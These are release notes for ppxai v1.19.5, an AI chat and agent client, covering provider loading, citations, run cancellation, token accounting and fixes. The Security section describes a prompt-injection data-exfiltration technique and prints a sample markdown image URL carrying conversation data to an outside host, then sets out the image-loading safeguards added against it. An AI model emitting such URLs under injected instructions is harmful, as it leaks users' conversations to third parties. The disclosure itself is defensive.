# Release Notes — v1.19.5

> **Scope:** five ADRs (0016–0020), cancels that really stop a run,
> cached-token accounting, a new default provider, Python 3.15, and a
> round of fixes found by the tai client.
>
> - **One breaking import:** `from ppxai import EngineClient` is gone; use
>   `from ppxai.engine import EngineClient` (see "Upgrade").
> - **New default provider:** OpenRouter with `openai/gpt-5.6-luna`. A
>   fresh install needs `OPENROUTER_API_KEY`; existing configs keep their
>   own `default_provider`.
> - **Security:** the web UI no longer loads remote images in an answer by
>   itself, which a prompt injection could use to send conversation data
>   to another host.
> - **Faster start:** provider SDKs load on first use (ADR 0016).
>   `import ppxai.engine` went from 2.03 s to 0.83 s on the macOS dev
>   host, and `import ppxai.version` from 2.37 s to 0.08 s.
>
> The v1 API gateway (`POST /v1/oneshot`) is unchanged on the wire:
> `usage.prompt_tokens` still counts all input, cached included. Only the
> cost ppxai records for a oneshot changes (see "Cached input tokens").

## Branch

`feature/v1.19.5`, from master @ v1.19.4. `CHANGELOG.md` `[1.19.5]` lists
every change; these notes cover what an operator or integrator needs to
know.

## Security

### Remote images in an answer wait for the user

A markdown image in an answer used to be fetched as soon as the answer
rendered. An image URL written after a prompt injection
(`![x](https://host/a.png?d=...)`) could send conversation data to that
host, or reach a loopback or intranet address from the browser.

Now only images the ppxai server serves load by themselves: relative
paths, the page's own origin, `data:image/` and `blob:`. An HTTPS image
from another host shows as a link, and the message gets a bar naming the
hosts, how many URLs carry a query, and a **Load images in this
conversation** button. Once allowed, the images load through the new
`GET /files/remote-image`, which:

- fetches HTTPS only, from public addresses only (every resolved address
  and every redirect is checked, and TLS is verified against the host
  name);
- caps each image at 10 s, 10 MB and 3 redirects, and accepts raster types
  only (no SVG);
- answers only with a key the served page carries, so a model cannot point
  an image at the route itself;
- ignores proxy environment variables.

`GET /` also sends `Content-Security-Policy: img-src 'self' data: blob:`.
VSCode's webview already blocked remote images, and the TUIs fetch none.

## Breaking changes

- **`from ppxai import EngineClient` is gone** (ADR 0016 step 5). Use
  `from ppxai.engine import EngineClient`, the documented form since
  v1.12.0. `import ppxai` now loads no engine. Nothing in this repo or in
  ppxai-sre used the old form.
- **`register_provider()` and the package-level provider re-exports are
  gone** (`from ppxai.engine.providers import GeminiProvider`, …). Import a
  class from its own module.
- **`ppxai.engine.ChatResponse` is removed.** Nothing constructed it.
- **VS Code: `run_shell` and the shell-consent dialog's "Run in Terminal"
  type the command without pressing Enter** (ADR 0020). You press Enter.

## Provider SDKs load on demand (ADR 0016)

The provider registry is now a table, and a provider module (and its SDK)
is imported the first time it is used. Importing the engine no longer
loads the Gemini, Anthropic or OpenAI-native modules, or the `anthropic`
and `google.genai` SDKs.

- A switch to a provider that isn't loaded yet shows "Loading the gemini
  provider…" and "Loaded the gemini provider (0.5 s)." in all four
  clients. A failed load names the missing module and, for Gemini and
  Anthropic, the extra to install. The old provider stays active.
- `ppxai-server --version`, `--registry-contract` and `--list --json` take
  about 1.8 s, down from about 3.2 s.
- **Out-of-repo PyInstaller builds** (ppxai-sre's agent specs) must list
  every module in `_PROVIDER_MODULES` and `_FALLBACK` as hiddenimports.
  Otherwise a binary breaks when it switches provider, not when it is
  built.

## Citations: one contract for chat, `/run` and `/task` (ADR 0019)

- Every search in a turn numbers its results from one list, so the
  model's `[n]` points at one source, also across two searches.
- The sources are stored on the answer: they are saved with the session,
  restored on load, listed by `/export`, and never sent back to the
  model.
- **Every client lists an answer's numbered sources:** web, VSCode,
  ppxaide and the Rich TUI. A `/run` or `/task` result does too, and
  `GET /v1/agent/runs/{id}` has a `sources` list.
- A grounded `/run` (`execution.run.grounding: retrieve`) keeps its
  sources, so its `[n]` resolve.
- Gemini's own search now adds `[n]` markers to the answer instead of a
  `**Sources:**` block the text never referenced. Its expiring
  `vertexaisearch` redirect links are resolved once to the real pages.
- Chat no longer asks the model for inline URLs. **If your own
  `ppxai-config.json` prompt says "cite sources as markdown links"**,
  change it to ask for numbers, or the model may produce both.

## Runs: conversations, cancels, listing

- **Runs know their conversation** (ADR 0018). `RunMeta` gains
  `session_id` and `merged_at`, and `GET /v1/agent/runs` gains
  `?session=` and `?status=`. A result merges once: a run from another
  conversation gets 409 `session_mismatch`, and a second merge gets 409
  `already_merged`. Runs from before this release have `session_id`
  `null` and merge into the active conversation, once.
- **`/task ls` and `/run ls` list the current conversation's runs** in
  all four clients. `--all` lists every conversation and `--status`
  filters.
- **A cancel stops the model call and the running tool.** A cancelled
  `/run` or `/task` used to wait for the model call, or the tool, to
  finish. The connection to the provider is now closed at once. A tool
  gets up to 5 s to clean up, and one cut off mid-way can leave a partial
  file behind.
  - A cancelled `/task` can be resumed; a `/run` can't.
  - Whether the provider stops billing for a closed connection depends on
    the provider. An aborted call's usage is not recorded.
  - A budget cap still waits for the tool to finish.
  - `POST /v1/oneshot` is unchanged.
- **`events.jsonl` records how each tool ended:** a `tool_result` event
  with `status` `ok`, `error` or `cancelled`. The web and VSCode run views
  show it as ✓, ✗ or ■.

## `ppxai-server --owned` (ADR 0017)

A server its parent process owns, for a client that starts the server as
its own child, such as tai:

- The parent passes `PPXAI_API_TOKEN`, and every route requires that
  bearer, `/health` included; no loopback request is exempt.
- The server binds `127.0.0.1` on port 0 and prints
  `{"host", "port", "pid", "version"}` as its first stdout line.
- On Linux and macOS it stops when its stdin pipe closes.

Without the flag nothing changes.

## Cached input tokens

Input is billed in three classes (plain, cache write, cache read), and
every provider now reports them the same way:

- `prompt_tokens` is uncached input;
- `cache_read_input_tokens` and `cache_creation_input_tokens` are the
  cached classes;
- `total_tokens` is all input plus output.

Before, Anthropic's cache tokens were dropped. OpenAI and Gemini cached
input was priced at the full input rate; it is now priced at the
cache-read rate. The usage badge reads
`52.6K↓ (48.1K cached)/477↑ $0.0277`, and `/usage`, `/cost` and `/status`
list the cached part. Older session and usage files load with the cache
counts at zero. `/v1/oneshot` responses keep `usage.prompt_tokens` as all
input; only the cost ppxai records for them changes.

## Model and config changes

- **Default chat provider: OpenRouter with `openai/gpt-5.6-luna`.**
  - It is priced at $0.20 / $1.20 per MTok ($0.40 / $1.80 above 272K
    input), with a 1.05M context.
  - It was checked live on 2026-11-21, but is not yet benchmarked in
    ppxai. OpenAI reports weak long-context recall (MRCR 41.3%).
  - A new shipped facts row drops `temperature` and `top_p` for
    `openai/gpt-5.6*`: under the shipped `require_parameters` routing,
    either one left no endpoint.
- **Anthropic:** the example configs list `claude-opus-5-5`,
  `claude-sonnet-5-5`, `claude-haiku-5-5` and `claude-fable-5-2`. The
  default is `claude-opus-5-5`.
- **Anthropic fixes:**
  - Tool calls now work; they failed at the first call with
    `KeyError: 'tool'`.
  - `/v1/oneshot` with a JSON schema no longer gets a 400.
- **Gemini without `google-genai`:** tool calls work again. ppxai now
  returns the `thought_signature` the OpenAI-compatible endpoint requires.
- **`/doctor` deprecation warnings:**

  | Model names | Shutdown | Replacement |
  |---|---|---|
  | `gemini-3.7-flash` | Redirected now | `gemini-3.8-flash` |
  | `gpt-4o`, `gpt-4o-mini`, `gpt-4.1`, `gpt-4.1-mini`, and their dated snapshots | 2027-01-14 | `gpt-6-luna` |
  | `gpt-5`, `gpt-5-mini`, `gpt-5-nano`, `gpt-5-pro`, `o3`, `o3-pro` | 2026-12-11 | The `gpt-5.6` line (`sol`, `terra`, `luna`) |

- **Python 3.15:** ppxai runs and builds on 3.15. `uv.lock` moves 14
  packages to releases with 3.15 wheels, and PyInstaller moves to 6.22.3.
  Python 3.10 keeps the older pillow and pydantic lines.

## Other changes

- **`/terminal [alias] [-- command]`** (ADR 0020): open or focus a named
  terminal, and type a command into it without running it.
- **`GET /sessions/current/messages`** returns the conversation as turns.
  The web UI now uses it to show a restored or loaded conversation, which
  used to stay empty.
- **`@` completion inserts the file's path**, quoting it when needed. It
  finds files past large build folders such as `target/`.
- **Web UI:**
  - Code blocks in answers are syntax-highlighted.
  - Events in a command's reply are no longer dropped.
  - The server badge no longer offers a click that does nothing.
- **Sessions:**
  - An attachment survives its session's first save as a folder.
  - Two conversations started in the same second get distinct names.
- **Windows:** usage events from two ppxai processes at once are no longer
  lost, so `/cost` no longer under-reports.
- **VSCode:**
  - Start Server is no longer killed by `.venv` auto-activation.
  - Closing the server terminal stops the whole server on Windows.
  - No schema-guard warning appears while no server is connected.
- **ppxai-desktop:**
  - It stops the whole server tree on a start-up timeout.
  - It opens the SSH hub unlocked when `remote.hosts` is set.
- **Other clients and tools:**
  - ppxaide shows images inside tai.
  - `/edit`'s Cancel ends the command.
  - `/show` spells `true`, `false` and `null` as the file does.
  - `/chat` answers 409, not 500, on a mid-run model switch.
  - A port already in use is reported as `bind_failed`.

## Verification

- **Full suite at `7b6065a4`** (2026-11-29), 0 failed everywhere:

  | Host | Passed | Skipped |
  |---|---|---|
  | Windows, Python 3.15.2 | 7,883 | 94 |
  | Windows VM | 7,894 | 83 |
  | Linux, Python 3.10 | 8,027 | 9 |
  | macOS, Python 3.11 | 8,029 | 7 |

  The Windows skips are platform gates.
- **Windows binaries:** all four, built and installed from `7b6065a4`,
  report 1.19.5. The installed web UI matches the checkout, and the VSIX
  installs. The installed server answers
  `GET /sessions/current/messages` and serves the new web code.
- **Live provider checks:** OpenRouter `openai/gpt-5.6-luna` (plain reply
  and two-round tool call), Anthropic `/task` runs with one and two
  `read_file` steps, and Gemini `gemini-3.8-flash` tool calls over the
  OpenAI-compatible path.
- **GitHub CI:** the Python job passes. The Playwright e2e job has failed
  on every push since 2026-11-11, because GitHub's `ubuntu-latest` moved
  to Ubuntu 26.04, which Playwright 1.57.0 does not support ("Playwright
  does not support chromium on ubuntu26.04-x64"). No test failed. The
  release workflow's `test` job runs the same step, and every build job
  depends on it. Both jobs now run on `ubuntu-24.04`.

## Upgrade

1. **Importers:** replace `from ppxai import EngineClient` with
   `from ppxai.engine import EngineClient`, and import provider classes
   from their own modules.
2. **PyInstaller builds outside this repo:** add every module in
   `ppxai.engine.providers._PROVIDER_MODULES` and `_FALLBACK` to
   `hiddenimports`.
3. **Fresh installs:** set `OPENROUTER_API_KEY`, or set `default_provider`
   to a provider you have a key for.
4. **Custom system prompts** that ask for markdown-link citations: ask for
   `[n]` numbers instead.
5. **VS Code users:** `run_shell` now types the command, and you press
   Enter.
6. Run `/doctor` to see deprecated model rows in your config.
